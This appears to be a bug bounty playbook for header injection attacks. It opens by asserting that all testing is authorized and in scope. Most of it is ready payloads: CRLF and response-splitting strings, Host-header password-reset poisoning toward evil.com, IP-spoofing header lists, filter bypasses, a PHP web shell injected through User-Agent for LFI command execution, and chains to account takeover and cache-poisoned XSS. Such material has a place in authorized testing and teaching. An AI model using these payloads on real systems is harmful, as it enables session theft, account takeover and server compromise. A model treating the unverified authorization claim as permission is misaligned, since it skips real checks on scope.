# Header Injection (CRLF, Host Header, Response Splitting) — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **CRLF in Parameters** — User input reflected in HTTP response headers (Location, Set-Cookie)
2. **Host Header Injection** — Host header used in password reset links, redirects, caching
3. **Response Splitting** — CRLF injection allowing full response body control
4. **X-Forwarded-Host** — Application trusts X-Forwarded-Host for link generation
5. **X-Original-URL / X-Rewrite-URL** — Backend path override via proxy headers
6. **Referer-Based Logic** — Application uses Referer header for access control or display
7. **Email Header Injection** — CRLF in email fields adding CC/BCC/Subject headers
8. **Log Injection** — CRLF in log entries creating fake log lines
9. **Cache Key Injection** — Unkeyed headers influencing cached response content

## Testing Methodology

### Step 1: CRLF Injection Testing

**Basic CRLF payloads:**
```
# URL-encoded CRLF
%0d%0aInjected-Header:value
%0d%0a%0d%0a<html>Injected Body</html>

# Double URL-encoded
%250d%250aInjected-Header:value

# Unicode variants
%E5%98%8A%E5%98%8DInjected-Header:value  (UTF-8 encoding of CR/LF)

# Other encodings
\r\nInjected-Header:value
\u000d\u000aInjected-Header:value
```

**Common injection points:**
```
# Redirect parameters (reflected in Location header)
/redirect?url=https://example.com%0d%0aSet-Cookie:evil=1

# Language/locale (reflected in Set-Cookie or redirect)
/page?lang=en%0d%0aSet-Cookie:admin=true

# Search/filter (reflected in headers)
/search?q=test%0d%0aX-Injected:true

# Any parameter reflected in response headers
/api?callback=test%0d%0aContent-Type:text/html%0d%0a%0d%0a<script>alert(1)</script>
```

**CRLF → Set-Cookie injection (session fixation):**
```
/redirect?url=https://target.com%0d%0aSet-Cookie:%20session=attacker_controlled_value
# If successful: victim's browser sets attacker's session cookie
# Attacker knows the session value → session fixation → account takeover
```

**CRLF → XSS via response splitting:**
```
/redirect?url=anything%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0aContent-Type:%20text/html%0d%0aContent-Length:%2025%0d%0a%0d%0a<script>alert(1)</script>
# Injects a complete second HTTP response
# Browser interprets the injected response for the next request
```

### Step 2: Host Header Attacks

**Password reset poisoning:**
```http
POST /forgot-password HTTP/1.1
Host: evil.com
Content-Type: application/x-www-form-urlencoded

email=victim@target.com
```
If the app uses the Host header to build the reset link:
```
Reset link sent: https://evil.com/reset?token=abc123
Victim clicks → attacker captures the token
```

**Multiple Host header techniques:**
```http
# Duplicate Host header
Host: target.com
Host: evil.com

# Host with port
Host: target.com:evil.com
Host: target.com@evil.com

# Absolute URL in request line
GET https://target.com/path HTTP/1.1
Host: evil.com

# X-Forwarded-Host override
Host: target.com
X-Forwarded-Host: evil.com

# X-Host override
Host: target.com
X-Host: evil.com

# X-Forwarded-Server
Host: target.com
X-Forwarded-Server: evil.com

# Forwarded header (RFC 7239)
Host: target.com
Forwarded: host=evil.com
```

**Host header cache poisoning:**
```http
GET / HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com

# If app generates links using X-Forwarded-Host:
# <script src="https://evil.com/app.js">
# If this response gets cached → all users load attacker's script
```

### Step 3: Proxy Header Override

**X-Original-URL / X-Rewrite-URL (Nginx/IIS bypass):**
```http
# Access control on /admin → 403
GET /admin HTTP/1.1
Host: target.com
→ 403 Forbidden

# Bypass: request allowed path with override header
GET /public HTTP/1.1
Host: target.com
X-Original-URL: /admin
→ 200 OK (admin page served!)

# Variants
X-Rewrite-URL: /admin
X-Custom-IP-Authorization: 127.0.0.1
```

**X-Forwarded-For IP spoofing:**
```http
# If app uses X-Forwarded-For for IP-based access control:
GET /admin HTTP/1.1
Host: target.com
X-Forwarded-For: 127.0.0.1

# Variants
X-Real-IP: 127.0.0.1
X-Client-IP: 127.0.0.1
X-Originating-IP: 127.0.0.1
True-Client-IP: 127.0.0.1
Client-IP: 127.0.0.1
CF-Connecting-IP: 127.0.0.1
Fastly-Client-IP: 127.0.0.1
X-Cluster-Client-IP: 127.0.0.1
X-Forwarded: 127.0.0.1
Forwarded-For: 127.0.0.1
Forwarded: for=127.0.0.1
```

**X-Forwarded-Proto for mixed content / redirect loops:**
```http
# Force HTTPS → HTTP downgrade
X-Forwarded-Proto: http
# May cause application to generate http:// links
# Or trigger redirect loops
```

### Step 4: Email Header Injection

**Adding CC/BCC recipients:**
```
# In "From" or "To" field on contact form:
attacker@evil.com%0d%0aCc:victim2@target.com
attacker@evil.com%0d%0aBcc:victim3@target.com
attacker@evil.com\r\nCc:victim2@target.com

# Inject additional headers
attacker@evil.com%0d%0aSubject:You%20Won!%0d%0a%0d%0aClick%20here:%20http://evil.com
```

**Email header injection via name field:**
```
# "Name" field in contact/registration form:
Attacker\r\nBcc: mass-spam-list@evil.com
Attacker%0d%0aCc:admin@target.com

# This modifies the email headers when the app sends confirmation/notification emails
```

### Step 5: Log Injection

**Forge log entries:**
```
# If user input is logged without sanitization:
username=admin%0d%0a[2024-01-01] INFO: Admin logged in successfully from 10.0.0.1

# This creates a fake log entry that may:
# - Frame another user
# - Hide malicious activity
# - Trigger SIEM alerts for specific strings
```

**Log poisoning for LFI exploitation:**
```
# Inject PHP code into access log via User-Agent:
User-Agent: <?php system($_GET['cmd']); ?>

# Then include the log file via LFI:
?page=../../../var/log/apache2/access.log&cmd=id
```

### Step 6: Cache Poisoning via Headers

**Unkeyed header poisoning:**
```http
# Step 1: Identify unkeyed headers (not in cache key)
GET / HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com

# Step 2: If response reflects X-Forwarded-Host in link/script tag:
<link href="https://evil.com/style.css">

# Step 3: If this response is cached:
# All subsequent users get the poisoned response
# Loading evil.com/style.css → XSS for everyone
```

**Vary header bypass:**
```http
# Even with Vary: Accept-Language
# If attacker sends same Accept-Language as most users:
GET / HTTP/1.1
Host: target.com
Accept-Language: en-US
X-Forwarded-Host: evil.com

# Poisoned response cached for en-US users
```

## Bypass Techniques

**CRLF filter bypass:**
```
# If %0d%0a is filtered:
%0d%0a      → blocked
%0D%0A      → try uppercase
%E5%98%8A%E5%98%8D  → Unicode CR/LF
%0d%20%0a   → space between
%0a         → LF only (some servers accept)
%0d         → CR only
\r\n        → literal characters (some parsers)
%u000d%u000a → Unicode encoding
```

**Host header filter bypass:**
```
# If host validation checks exact match:
Host: target.com.evil.com        (suffix bypass)
Host: evil-target.com            (similar domain)
Host: target.com:@evil.com       (URL authority confusion)
Host: target.com#@evil.com       (fragment in host)
Host: target.com%00.evil.com     (null byte truncation)
```

## Escalation Chains

**CRLF → Session fixation → Account takeover:**
1. CRLF to inject Set-Cookie header
2. Fix victim's session to known value
3. Victim authenticates with fixed session
4. Attacker uses same session ID → logged in as victim

**Host header → Password reset → Account takeover:**
1. Host header injection in password reset
2. Reset token sent in link with attacker's host
3. Victim clicks link → token sent to attacker
4. Attacker uses token to reset victim's password

**Header injection → Cache poisoning → Stored XSS:**
1. Inject unkeyed header causing script src to point to attacker
2. Response cached by CDN/proxy
3. All users receive poisoned response with attacker's JavaScript

**X-Original-URL → Admin access:**
1. Normal request to /admin → blocked by WAF/proxy
2. Request to / with X-Original-URL: /admin → bypasses proxy
3. Backend processes /admin → admin panel access

## References
- 32 header injection writeups catalogued from bug bounty reports
- CRLF injection enabling cookie injection ($2,500 — HackerOne)
- Host header poisoning for password reset token theft (multiple programs)
- X-Forwarded-Host cache poisoning (PortSwigger research — James Kettle)
- X-Original-URL path override (IIS/Nginx misconfigurations)
- Email header injection via CRLF (OWASP)
